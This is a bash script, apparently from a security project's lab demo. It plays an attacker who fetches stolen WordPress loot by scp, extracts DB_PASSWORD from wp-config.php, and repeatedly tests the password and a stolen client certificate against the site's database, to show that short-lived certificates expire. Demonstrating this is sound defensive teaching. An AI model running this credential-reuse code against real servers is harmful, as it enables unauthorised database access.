#!/usr/bin/env bash
# Copyright (c) 2026 Christian Scheller · keyleash · SPDX-License-Identifier: AGPL-3.0-or-later
# macOS-Version der Angriffsdemo: die Workstation des Angreifers.
# Das Einsammeln der Beute (einbruch) passiert auf dem Webserver mit deploy/wp-angriff-demo.sh –
# nur dort kann der Code als Webserver-Benutzer die Dateien lesen. Dieses Skript tut den zweiten
# Teil auf dem Mac: die erbeutete Beute von einem anderen Rechner aus an der Datenbank ausprobieren.
# macOS version of the attack demo: the attacker's workstation. Collecting the loot (einbruch) happens
# on the web server with deploy/wp-angriff-demo.sh; this script does the second part on the Mac.
#
#   bash wp-angriff-demo-mac.sh holen USER@WEBSERVER   Beute vom Webserver holen (scp)
#   bash wp-angriff-demo-mac.sh nutzen --host VM_IP [ORDNER]      einmal ausprobieren
#   bash wp-angriff-demo-mac.sh beobachten --host VM_IP [ORDNER]  alle 15 s, bis nichts mehr geht
#   bash wp-angriff-demo-mac.sh aufraeumen            geholte Beute löschen
#
# Voraussetzungen auf dem Mac: ein MariaDB- oder MySQL-Client (brew install mariadb) und openssl.
# --host ist nötig, weil die Beute als Datenbankadresse „localhost“ enthält (aus Sicht des Webservers);
# vom Mac aus ist das Ziel die Adresse der WordPress-VM. Deren Datenbank muss vom Mac erreichbar sein.
set -uo pipefail
LANGSEL=${KEYLEASH_LANG:-de}
LOOT=${KEYLEASH_LOOT:-$HOME/keyleash-beute}
HOST="" PORT="" CLIENTBIN="" SRC=""
ARGS=()
while [ $# -gt 0 ]; do
  case "$1" in
    --host) HOST=$2; shift 2 ;; --port) PORT=$2; shift 2 ;;
    --client) CLIENTBIN=$2; shift 2 ;; --lang) LANGSEL=$2; shift 2 ;;
    --loot) LOOT=$2; shift 2 ;;
    *) ARGS+=("$1"); shift ;;
  esac
done
set -- "${ARGS[@]:-}"
CMD=${1:-help}; SRC=${2:-}
t() { if [ "${LANGSEL:0:2}" = en ]; then printf '%s' "$2"; else printf '%s' "$1"; fi; }
if [ -t 1 ]; then R=$'\e[31m' G=$'\e[32m' Y=$'\e[33m' B=$'\e[1m' N=$'\e[0m'; else R= G= Y= B= N=; fi
say()  { echo "  $*"; }
good() { echo "  ${G}✔${N} $*"; }
die()  { echo "  ${R}✘ $*${N}" >&2; exit 1; }

# --- Hilfen, portabel zwischen macOS (BSD) und Linux (GNU) ---
epoch_of() {   # Datumszeichenkette -> Unix-Sekunden (erst GNU date, dann BSD/macOS)
  date -d "$1" +%s 2>/dev/null && return 0
  local s="${1% GMT}"
  date -j -u -f "%b %e %H:%M:%S %Y" "$s" +%s 2>/dev/null && return 0
  date -j -u -f "%b %d %H:%M:%S %Y" "$s" +%s 2>/dev/null && return 0
  return 1
}
cert_left() {   # cert.pem -> Restsekunden (leer, wenn nicht ermittelbar)
  local end ep
  end=$(openssl x509 -in "$1" -noout -enddate 2>/dev/null | cut -d= -f2) || return 0
  ep=$(epoch_of "$end") || return 0
  echo $(( ep - $(date +%s) ))
}
cfgval() {   # cfgval DATEI KONSTANTE  (ohne python3: perl ist auf jedem Mac da)
  CK="$2" perl -0777 -ne '
    my $k = $ENV{CK};
    print $2 if /define\(\s*["\x27]\Q$k\E["\x27]\s*,\s*(["\x27])(.*?)(?<!\\)\1\s*\)/s;
  ' "$1" 2>/dev/null
}
detect_client() {
  if [ -z "$CLIENTBIN" ]; then
    if command -v mariadb >/dev/null; then CLIENTBIN=mariadb
    elif command -v mysql >/dev/null; then CLIENTBIN=mysql
    else die "$(t 'kein mariadb-/mysql-Client gefunden' 'no mariadb/mysql client found'): brew install mariadb"; fi
  fi
  command -v "$CLIENTBIN" >/dev/null || die "$(t 'Client nicht gefunden' 'client not found'): $CLIENTBIN"
  if "$CLIENTBIN" --version 2>/dev/null | grep -qi mariadb; then KIND=mariadb; else KIND=mysql; fi
}
latest() { ls -1d "$LOOT"/2* 2>/dev/null | tail -1; }

# Verbindungsflags je nach Client
nossl_flags() { if [ "$KIND" = mariadb ]; then echo "--skip-ssl"; else echo "--ssl-mode=DISABLED"; fi; }
cert_flags()  {   # $1=cert $2=key
  if [ "$KIND" = mariadb ]; then echo "--ssl-cert=$1 --ssl-key=$2 --ssl-verify-server-cert=0"
  else echo "--ssl-mode=REQUIRED --ssl-cert=$1 --ssl-key=$2"; fi
}
count_sql() { echo "SELECT COUNT(*) FROM information_schema.tables WHERE table_schema='$1'"; }

try_loot() {   # try_loot ORDNER -> 0, wenn irgendein Zugang noch geht
  local d=$1 any=1 host port pw out dbuser dbname dbhost certuser
  dbuser=$(sed -n 's/^DB_USER=//p' "$d/meta"); dbname=$(sed -n 's/^DB_NAME=//p' "$d/meta")
  dbhost=$(sed -n 's/^DB_HOST=//p' "$d/meta"); certuser=$(sed -n 's/^CERT_USER=//p' "$d/meta")
  host=$HOST
  if [ -z "$host" ]; then
    host=${dbhost%%:*}
    case "$host" in localhost|127.*|::1|"")
      die "$(t 'Die Beute nennt als Datenbank „localhost“ – das wäre dieser Mac. Ziel ist die WordPress-VM: --host VM_IP angeben.' 'The loot names the database as localhost – that would be this Mac. The target is the WordPress VM: pass --host VM_IP.')" ;;
    esac
  fi
  port=$PORT; [ -n "$port" ] || { port=3306; [[ "$dbhost" == *:* ]] && port=${dbhost##*:}; }

  if [ -f "$d/config.php" ]; then pw=$(cfgval "$d/config.php" DB_PASSWORD); else pw=""; fi
  if [ -n "$pw" ]; then
    if out=$(MYSQL_PWD="$pw" "$CLIENTBIN" -h "$host" -P "$port" -u "$dbuser" $(nossl_flags) -N -e "$(count_sql "$dbname")" 2>&1); then
      echo "  ${R}${B}✔ $(t 'Passwort funktioniert' 'password works'): $out $(t 'Tabellen lesbar – dauerhaft, bis jemand das Passwort ändert' 'tables readable – permanently, until someone changes the password')${N}"; any=0
    else good "$(t 'Passwort abgewiesen' 'password refused'): $(echo "$out" | tail -1 | sed 's/^ERROR [0-9]* ([^)]*): //')"; fi
  else say "$(t 'kein Passwort in der Beute' 'no password in the loot')"; fi

  if [ -f "$d/cert.pem" ] && [ -f "$d/key.pem" ]; then
    if out=$("$CLIENTBIN" -h "$host" -P "$port" -u "$certuser" $(cert_flags "$d/cert.pem" "$d/key.pem") -N -e "$(count_sql "$dbname")" 2>&1); then
      local left; left=$(cert_left "$d/cert.pem")
      echo "  ${Y}✔ $(t 'gestohlenes Zertifikat funktioniert noch' 'stolen certificate still works'): $out $(t 'Tabellen' 'tables')${left:+ – $(t 'noch' 'for another') ${left}s}${N}"; any=0
    else good "$(t 'gestohlenes Zertifikat abgewiesen' 'stolen certificate refused'): $(echo "$out" | tail -1 | sed 's/^ERROR [0-9]* ([^)]*): //')"; fi
  fi
  return $any
}

case "$CMD" in
  holen|fetch)
    [ -n "$SRC" ] || die "$(t 'Quelle angeben' 'give the source'): bash $0 holen USER@WEBSERVER"
    mkdir -p "$LOOT"; chmod 700 "$LOOT"
    echo; echo "${B}▶ $(t 'Beute vom Webserver holen' 'Fetching the loot from the web server')${N}"
    say "$(t 'Auf dem Webserver muss die Beute für deinen SSH-Benutzer lesbar liegen. Dort einmal:' 'On the web server the loot must be readable for your SSH user. There, once:')"
    say "    sudo cp -r /root/keyleash-beute ~ && sudo chown -R \$USER ~/keyleash-beute"
    scp -r "$SRC:keyleash-beute/"* "$LOOT/" || die "scp"
    good "$(t 'geholt nach' 'fetched to'): $LOOT"; ls -1d "$LOOT"/2* 2>/dev/null | sed 's/^/    /' ;;
  nutzen|use)
    d=${SRC:-$(latest)}; [ -n "$d" ] && [ -f "$d/meta" ] || die "$(t 'keine Beute – zuerst holen' 'no loot – run holen first')"
    detect_client
    echo; echo "${B}▶ $(t 'Der Angreifer nutzt die Beute von seinem Rechner' 'The attacker uses the loot from their own machine') ($(basename "$d"), $CLIENTBIN/$KIND)${N}"
    try_loot "$d" ;;
  beobachten|watch)
    d=${SRC:-$(latest)}; [ -n "$d" ] && [ -f "$d/meta" ] || die "$(t 'keine Beute – zuerst holen' 'no loot – run holen first')"
    detect_client
    echo; echo "${B}▶ $(t 'Beute alle 15 s ausprobieren (Abbruch: Strg+C)' 'trying the loot every 15 s (stop: Ctrl+C)')${N}"
    while echo "  [$(date +%H:%M:%S)]" && try_loot "$d"; do sleep 15; done
    echo "  ${G}${B}$(t 'Die Beute ist wertlos.' 'The loot is worthless.')${N}" ;;
  aufraeumen|cleanup) rm -rf "$LOOT"; good "$(t 'Beute gelöscht' 'loot deleted')" ;;
  *) sed -n '3,17p' "$0" | sed 's/^# \{0,1\}//' ;;
esac
